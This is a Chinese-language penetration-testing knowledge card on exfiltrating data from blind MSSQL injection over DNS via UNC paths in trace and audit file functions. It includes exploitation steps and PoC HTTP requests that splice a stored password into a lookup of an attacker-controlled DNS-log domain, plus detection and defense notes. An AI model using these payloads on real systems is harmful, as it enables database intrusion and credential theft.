---
id: web-generic-sqli-mssql-dns-oob-fn-xe-trace-file-unc
title: MSSQL 无堆叠盲注 DNS 带外：fn_xe_file_target_read_file / fn_trace_gettable 的 UNC 路径外带数据
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-dns-oob-file-target-functions
tags:
- mssql
- sql-server
- sqli
- dnslog
- oob
- blind
- unc
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V973
  verified_at: '2026-11-20T16:30:38+08:00'
  notes: 已对照原文与图02/03核对：fn_xe_file_target_read_file 与 fn_trace_gettable 的 UNC 拼接 payload 与原文一致，Collaborator 收到携带 Sup3rPassw0rD 的 DNS 解析；CONTROL SERVER 权限要求与原文相符；无需堆叠查询。文章仅声明在 SQL Server 2016SP2/2017/2019 测试，非受影响区间，未设 affected_versions。未复现。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-dns-oob-fn-xe-trace-file-unc/
draft: false
kb_aliases:
- fn_xe_file_target_read_file 带外
- fn_trace_gettable DNS
- fn_get_audit_file UNC
- MSSQL 禁用堆叠查询 DNS 外带
- 文件跟踪函数 UNC 路径
---

## 一句话结论

当 MSSQL 注入完全盲、且堆叠查询被禁用（无法 EXEC xp_cmdshell）时，可在 EXISTS 子查询中调用 fn_xe_file_target_read_file、fn_get_audit_file 或 fn_trace_gettable，把查询结果拼进 UNC 路径的主机名，SQL Server 访问该路径时触发 DNS 解析，数据随域名到达攻击者控制的 DNS 日志。

## 原理

- 这三个函数都接受文件路径参数并会打开或解析该路径；`\\<host>\<share>\<file>` 形式的 UNC 路径需要先解析主机名，Windows 在建立 SMB 访问前会发出 DNS 查询。
- 把子查询结果用字符串拼接放进主机名位置（如 `\\<数据>.<dnslog域>\1.xem`），DNS 查询名就携带了数据；权威 DNS 服务器日志记录完整查询名，攻击者读取日志即可还原。
- 为什么这条通道有价值：这些是函数调用，可出现在 `SELECT`/`EXISTS` 子查询中，不需要 `EXEC`、不需要语句分隔，因此不受“禁用堆叠查询”限制；它补上了 xp_cmdshell 被堆叠限制堵住时的 SQL Server DNS 带外通道。
- 权限边界：调用这些函数需要服务器控制权限（CONTROL SERVER）；UNC 路径还要求 SQL Server 服务账户能够发起 SMB/DNS 出站。
- DNS 长度限制：单个标签最长 63 字节，完整域名最长 253 字节；超长数据需用 SUBSTR 分段或十六进制编码分批外带。

## 触发条件

- 存在 MSSQL 注入，页面无回显、布尔/时间通道不可用或被严格限制；
- 堆叠查询被禁用，不能通过 EXEC xp_cmdshell 触发 DNS；
- 当前数据库账号具备 CONTROL SERVER 权限；
- 数据库主机允许出站 DNS（内网通常允许）；
- 攻击者拥有可查看解析日志的 DNS 平台或自建权威 DNS。

## 利用步骤

1. 用 `IS_SRVROLEMEMBER('sysadmin')` 或 `HAS_PERMS_BY_NAME(NULL,NULL,'CONTROL SERVER')` 确认权限。
2. 准备 DNS 记录平台，先用固定字符串让函数解析 `test.<dnslog域>`，确认解析可达。
3. 把子查询结果拼进 UNC 路径主机名，先用短数据（如库名）验证通道。
4. 分批读取目标字段，长数据用 SUBSTR/HEX 分段。
5. 从 DNS 日志还原数据。

## PoC

```http
GET /getItem?id=1+and+exists(select+*+from+fn_xe_file_target_read_file('C:\*.xel','\\'%2b(select+pass+from+users+where+id=1)%2b'.<dnslog域>\1.xem',null,null)) HTTP/1.1

GET /getItem?id=1+and+exists(select+*+from+fn_trace_gettable('\\'%2b(select+pass+from+users+where+id=1)%2b'.<dnslog域>\1.trc',default)) HTTP/1.1
```

`%2b` 为 URL 编码的 `+`，用于把子查询结果拼进路径；`fn_get_audit_file` 同样接受 UNC 路径，可替换函数名与文件后缀使用。

## 变体与关联

- [[web-generic-sqli-dnslog-oob-exfiltration]]：通用 DNS 带外卡（MySQL LOAD_FILE UNC、SQL Server xp_cmdshell ping / sp_OACreate）；本卡是其在“禁用堆叠查询”条件下的 MSSQL 函数通道变体，无需 EXEC。
- 变体：`fn_get_audit_file('\\<data>.<dnslog域>\1.xem', ...)`；把数据放在共享名或文件名位置；配合 HEX 处理特殊字符。
- 边界：账号无 CONTROL SERVER、SMB/DNS 出站被限制、DNS 被本地缓存或代理接管时链断。

## 检测与防御

- 检测：SQL Server 服务账户进程出现异常 DNS/SMB 出站；审计 fn_xe_file_target_read_file、fn_get_audit_file、fn_trace_gettable 的调用；参数中出现 UNC 路径与拼接。
- 防御：数据库账号最小权限（收回 CONTROL SERVER）；限制数据库主机出站 DNS/SMB；关闭详细错误回显；参数化查询从根源消除注入。
